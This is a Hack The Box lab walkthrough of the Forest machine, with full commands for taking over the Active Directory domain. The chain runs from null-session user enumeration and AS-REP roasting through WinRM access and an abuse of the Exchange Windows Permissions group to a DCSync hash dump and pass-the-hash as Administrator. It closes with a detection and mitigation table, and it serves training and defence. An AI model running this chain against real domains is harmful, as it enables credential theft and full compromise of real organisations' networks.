---
title: "Forest — Hack The Box AD Walkthrough"
description: "Complete Active Directory walkthrough of HTB Forest: unauthenticated user enumeration, AS-REP Roasting svc-alfresco, WinRM foothold, mapping Account Operators to Exchange Windows Permissions with BloodHound, granting DCSync rights, and obtaining Domain Admin."
pubDate: 2026-07-22
platform: "Hack The Box"
os: "Windows"
difficulty: "Easy"
category: "Active Directory"
order: 3
tags: ["htb", "active-directory", "as-rep-roasting", "bloodhound", "bloodyad", "dcsync", "exchange"]
---

## 1. Introduction

**Forest** demonstrates how an Active Directory domain can be completely compromised **without a single software exploit**—purely through identity hygiene and nested group privileges. Starting from zero credentials, we enumerate domain users via unauthenticated RPC, AS-REP Roast a service account, map a hidden privilege path through **Account Operators → Exchange Windows Permissions**, grant ourselves **DCSync** rights, and replicate the `Administrator` NT hash straight from the Domain Controller.

A key operational lesson is **tool flexibility**: rather than depending on PowerView on a Windows host (where AMSI and PowerShell Script Block Logging create heavy friction), Linux-side equivalents like **`bloodyAD`** execute the exact same LDAP ACL modifications cleanly over the network.

---

## 2. Complete Attack Chain

```text
Unauthenticated Attacker
          |
          v
  RPC / LDAP User Enumeration (SAMR Null Session)
   Target: svc-alfresco
          |
          v
  AS-REP Roasting (GetNPUsers.py)
   DONT_REQ_PREAUTH -> Hashcat -m 18200
          |
          v
  WinRM Shell (evil-winrm :5985)
   svc-alfresco (Service Accounts -> Account Operators)
          |
          v
  Create operator1 + Add to "Exchange Windows Permissions"
   Grant DCSync (WriteDacl on DC=htb,DC=local)
          |
          v
  impacket-secretsdump (MS-DRSR DCSync)
   Administrator NTLM Hash -> Pass-the-Hash
```

---

## 3. Reconnaissance & User Enumeration

Run a full TCP scan against the target:

```bash
sudo nmap -sC -sV -p- --min-rate 1500 <TARGET_IP> -oA nmap/forest
```

Open ports confirm a **Windows Server 2016 Domain Controller** (`FOREST.htb.local`):

```text
53/tcp    DNS
88/tcp    Kerberos
135/tcp   MSRPC
139/445   SMB
389/636   LDAP / LDAPS (Domain: htb.local)
3268/3269 Global Catalog
5985/tcp  WinRM
```

Add `htb.local` and `FOREST.htb.local` to `/etc/hosts` (required for Kerberos SPN resolution and BloodHound collection):

```bash
echo "<TARGET_IP> htb.local FOREST.htb.local" | sudo tee -a /etc/hosts
```

### Enumerating Domain Users (Null Session)

Legacy Windows domains and permissive `RestrictAnonymous` configurations allow unauthenticated clients to bind to the **SAMR (Security Account Manager Remote)** RPC interface (`MS-SAMR`) and enumerate user RIDs and `sAMAccountName` values without credentials:

```bash
rpcclient -U "" -N <TARGET_IP> -c "enumdomusers"
# Or via NetExec:
nxc smb <TARGET_IP> -u '' -p '' --users
```

- `-U "" -N`: send empty username and no password prompt (null session).
- `enumdomusers`: invoke SAMR enumeration to dump all domain user names and RIDs.

This returns a clean list of domain accounts:

```text
sebastien
lucinda
andy
mark
santi
svc-alfresco
```

Save those usernames into `users.txt` for targeted Kerberos testing.

---

## 4. Initial Access: AS-REP Roasting `svc-alfresco`

### Internal Mechanism: Kerberos Pre-Authentication

Under RFC 4120, Kerberos normally enforces **pre-authentication**: before the KDC issues a TGT (`AS-REP`), the client must prove knowledge of its password key by sending an encrypted timestamp (`PA-ENC-TIMESTAMP`) inside `AS-REQ`.

When an account has the **`UF_DONT_REQUIRE_PREAUTH`** flag (`0x400000` in `userAccountControl`) enabled, the KDC skips that verification entirely and immediately returns an `AS-REP` containing a portion encrypted with the account's long-term secret key. Any unauthenticated attacker who knows the username can capture that encrypted blob and crack it offline with zero lockout risk.

Test the enumerated user list with Impacket's `GetNPUsers.py`:

```bash
impacket-GetNPUsers htb.local/ -usersfile users.txt -dc-ip <TARGET_IP> -format hashcat -outputfile asrep.hash
```

| Flag | Purpose |
|---|---|
| `htb.local/` | Target domain with empty credentials (no password authentication required) |
| `-usersfile users.txt` | Test every candidate username for `DONT_REQ_PREAUTH` |
| `-dc-ip <TARGET_IP>` | Send `AS-REQ` directly to the Domain Controller KDC |
| `-format hashcat` | Output `$krb5asrep$` strings ready for Hashcat |

`svc-alfresco` returns a crackable AS-REP hash (`etype 23` RC4, Hashcat mode **`18200`**). Crack it offline:

```bash
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt -O
```

Recovered credentials:

```text
htb.local\svc-alfresco : s3rvice
```

Because **WinRM (`5985/tcp`)** is open, connect directly with `evil-winrm` and grab `user.txt`:

```bash
evil-winrm -i <TARGET_IP> -u svc-alfresco -p 's3rvice'
```

---

## 5. Privilege Escalation Path Discovery (BloodHound)

Run **`bloodhound-python`** directly from Kali (avoiding dropping `SharpHound.exe` to disk on the DC) to collect users, groups, sessions, and ACLs into a BloodHound ZIP:

```bash
bloodhound-python -d htb.local -u svc-alfresco -p 's3rvice' -ns <TARGET_IP> -c All --zip
```

Import the generated archive into BloodHound and query **Shortest Path to Domain Admins from `svc-alfresco`**. The graph reveals a textbook nested-group escalation path:

1. `svc-alfresco` → member of **`Service Accounts`** → nested inside **`Privileged IT Accounts`** → nested inside **`Account Operators`**.
2. **`Account Operators`** is a built-in privileged group that can create new domain users and add members to non-protected groups (those **without** `adminCount=1`)—which includes **`Exchange Windows Permissions`**.
3. In default **Shared Permissions** Exchange deployments, **`Exchange Windows Permissions`** holds **`WriteDacl`** directly on the domain root object (`DC=htb,DC=local`). Anyone who holds `WriteDacl` on the domain naming context can grant themselves **DCSync** extended rights (`DS-Replication-Get-Changes` + `DS-Replication-Get-Changes-All`).

*(This is why Tier-0 hygiene treats both `Account Operators` and `Exchange Windows Permissions` as equivalent to Domain Admin.)*

---

## 6. Exploiting Account Operators → Exchange Windows Permissions → DCSync

### Step 1: Create a Controlled Domain User & Add to Exchange Group

From your `evil-winrm` shell (or remotely using `bloodyAD`):

```powershell
net user operator1 'P@ssword123!' /add /domain
net group "Exchange Windows Permissions" operator1 /add /domain
```

*(Note: Why create a fresh user `operator1` instead of adding `svc-alfresco` directly? Because using a dedicated account keeps ACL/group modifications clearly isolated and preserves `svc-alfresco`'s original token cleanly—or you can add `operator1` and authenticate with it in the next command so its new Kerberos PAC reflects the updated group membership.)*

### Step 2: Grant `DCSync` Rights on `DC=htb,DC=local`

You can modify the domain root DACL either from Windows with **PowerView** or directly from Linux using **`bloodyAD`**:

**Option A — PowerView (Windows):**
```powershell
Import-Module .\PowerView.ps1
$SecPassword = ConvertTo-SecureString 'P@ssword123!' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('htb.local\operator1', $SecPassword)
Add-DomainObjectAcl -Credential $Cred -TargetIdentity "DC=htb,DC=local" -PrincipalIdentity operator1 -Rights DCSync
```

**Option B — `bloodyAD` (Linux — clean, avoids PowerShell AMSI & Script Block Logging):**
```bash
bloodyAD --host <TARGET_IP> -d htb.local -u operator1 -p 'P@ssword123!' \
  add genericAll 'DC=htb,DC=local' operator1
```

Under the hood, `bloodyAD` connects over LDAP/LDAPS, reads the current `ntSecurityDescriptor` on `DC=htb,DC=local`, appends an ACE granting `operator1` control (or specifically the two replication GUIDs `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2` and `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`), and writes the descriptor back.

### Step 3: Execute DCSync (`secretsdump.py`)

With replication permissions on the domain root, Impacket invokes **`MS-DRSR` `IDL_DRSGetNCChanges`** to impersonate a Domain Controller requesting replication updates—pulling the `Administrator` NT hash straight from `NTDS.dit` over RPC:

```bash
impacket-secretsdump 'htb.local/operator1:P@ssword123!'@<TARGET_IP> -just-dc-ntlm
```

- `-just-dc-ntlm`: request only NTLM hashes via DCSync (smaller footprint and cleaner output than dumping Kerberos keys and history).

---

## 7. Domain Admin Access (Pass-the-Hash)

Authenticate directly via WinRM using the dumped **Administrator** NTLM hash:

```bash
evil-winrm -i <TARGET_IP> -u Administrator -H '<ADMIN_NT_HASH>'
```

From there, read `C:\Users\Administrator\Desktop\root.txt`.

---

## 8. Detection & Defensive Remediation

| Stage | Relevant Telemetry / Event IDs | Mitigation |
|---|---|---|
| Anonymous SAMR enumeration | Windows Security `4624` (Logon Type `3`, `ANONYMOUS LOGON`), network monitoring on RPC/SMB | Enforce `RestrictAnonymous` / `Network access: Do not allow anonymous enumeration of SAM accounts` |
| AS-REP Roasting | Windows Security **`4768`** (`PreAuthType: 0`, `Ticket Encryption Type: 0x17`) | Audit and remove `DONT_REQ_PREAUTH` across all AD accounts |
| Account & Group Abuse | **`4720`** (user created), **`4728`/`4732`** (added to `Exchange Windows Permissions`) | Empty/minimize `Account Operators`; run Exchange in **Split Permissions** mode |
| Domain Root ACL Tampering | **`5136`** (Directory Service Object Modified on `DC=htb,DC=local` `ntSecurityDescriptor`) | Audit and remove `WriteDacl` / `GenericAll` ACEs on the domain naming context held by non-Tier-0 groups |
| DCSync | **`4662`** with replication GUIDs `1131f6aa` / `1131f6ad` from non-DC computer/user accounts | Restrict replication rights strictly to Domain Controllers and alert on unauthorized `DRSGetNCChanges` callers |

---

## 9. References

- **MS-SAMR** — *Security Account Manager (SAM) Remote Protocol*
- **MS-DRSR** — *Directory Replication Service (DRS) Remote Protocol* (`IDL_DRSGetNCChanges`)
- **RFC 4120** — *The Kerberos Network Authentication Service (V5)*
- **Microsoft Learn** — *Exchange Server Split Permissions*
- MITRE ATT&CK **T1558.004** — *AS-REP Roasting*
- MITRE ATT&CK **T1003.006** — *OS Credential Dumping: DCSync*
- MITRE ATT&CK **T1484** — *Domain or Tenant Policy Modification*
